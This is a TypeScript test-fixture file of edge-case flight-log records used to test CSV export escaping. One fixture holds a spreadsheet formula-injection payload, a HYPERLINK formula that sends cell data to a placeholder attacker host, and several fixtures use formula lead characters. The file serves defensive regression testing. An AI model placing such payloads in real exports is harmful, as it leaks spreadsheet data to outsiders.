/**
 * Shared edge-case FlightLeg fixtures for every CSV adapter test.
 *
 * Each leg targets a specific CSV-escaping pitfall so a single new
 * adapter automatically inherits these regression checks just by
 * importing them. Keep this file behaviour-only — no adapter-specific
 * assertions live here.
 */

import type { FlightLeg } from '@/types/flight';

const base: FlightLeg = {
  date: '2025-06-01',
  from: 'LLBG',
  to: 'LYPG',
  outUtc: '04:10',
  inUtc: '07:20',
  nextDayArrival: false,
  totalTime: '03:10',
  aircraftType: 'C560',
  aircraftReg: '4X-CMC',
  pic: 'Koren',
  pilotFunction: 'PIC',
  dayLandings: 1,
  isSimulator: false,
};

/** Remark contains the same character as the default delimiter (comma). */
export const legWithCommaInPic: FlightLeg = { ...base, pic: 'PILOTA, FIRSTA' };

/** Remark contains an embedded double quote (RFC 4180 requires doubling). */
export const legWithQuoteInPic: FlightLeg = { ...base, pic: 'O"Brien' };

/** Remark contains a newline (CRLF and LF both must be quoted). */
export const legWithNewlineInPic: FlightLeg = { ...base, pic: 'Line one\nLine two' };

/** Non-ASCII characters (combining accents, CJK, RTL). */
export const legWithUnicodePic: FlightLeg = { ...base, pic: 'Æsgård 한국어 شركة' };

/** Unusually long value (>1KB) — should not be truncated. */
export const legWithLongRemark: FlightLeg = { ...base, pic: 'X'.repeat(1500) };

/** Every optional field is undefined. Exporters must not emit "undefined". */
export const legWithEmptyOptionals: FlightLeg = {
  date: '2025-06-02',
  from: 'LLBG',
  to: 'LYPG',
  outUtc: '04:10',
  inUtc: '07:20',
  nextDayArrival: false,
  totalTime: '03:10',
  aircraftType: 'C560',
  aircraftReg: '4X-CMC',
  pilotFunction: 'FO',
  isSimulator: false,
};

/**
 * Spreadsheet formula payload in a crew-name column. A PDF is untrusted
 * input, and `pic` is copied out of it verbatim, so this is the shape of a
 * real attack: the export opens in Excel and =HYPERLINK fires a request.
 * See the neutraliseFormula note in src/lib/export/format.ts.
 */
export const legWithFormulaInPic: FlightLeg = {
  ...legWithEmptyOptionals,
  pic: '=HYPERLINK("http://attacker.example/?d="&A1,"payroll")',
};

/** The other three lead characters a spreadsheet treats as a formula. */
export const legWithPlusLeadPic: FlightLeg = { ...legWithEmptyOptionals, pic: '+1-555-0100' };
export const legWithMinusLeadPic: FlightLeg = { ...legWithEmptyOptionals, pic: '-MENASHE' };
export const legWithAtLeadPic: FlightLeg = { ...legWithEmptyOptionals, pic: '@SUM(A1:A9)' };

export const edgeCaseLegs: ReadonlyArray<{ name: string; leg: FlightLeg }> = [
  { name: 'comma in PIC', leg: legWithCommaInPic },
  { name: 'quote in PIC', leg: legWithQuoteInPic },
  { name: 'newline in PIC', leg: legWithNewlineInPic },
  { name: 'unicode in PIC', leg: legWithUnicodePic },
  { name: 'very long PIC', leg: legWithLongRemark },
  { name: 'empty optionals', leg: legWithEmptyOptionals },
  { name: 'formula in PIC', leg: legWithFormulaInPic },
  { name: 'plus-lead PIC', leg: legWithPlusLeadPic },
  { name: 'minus-lead PIC', leg: legWithMinusLeadPic },
  { name: 'at-lead PIC', leg: legWithAtLeadPic },
];
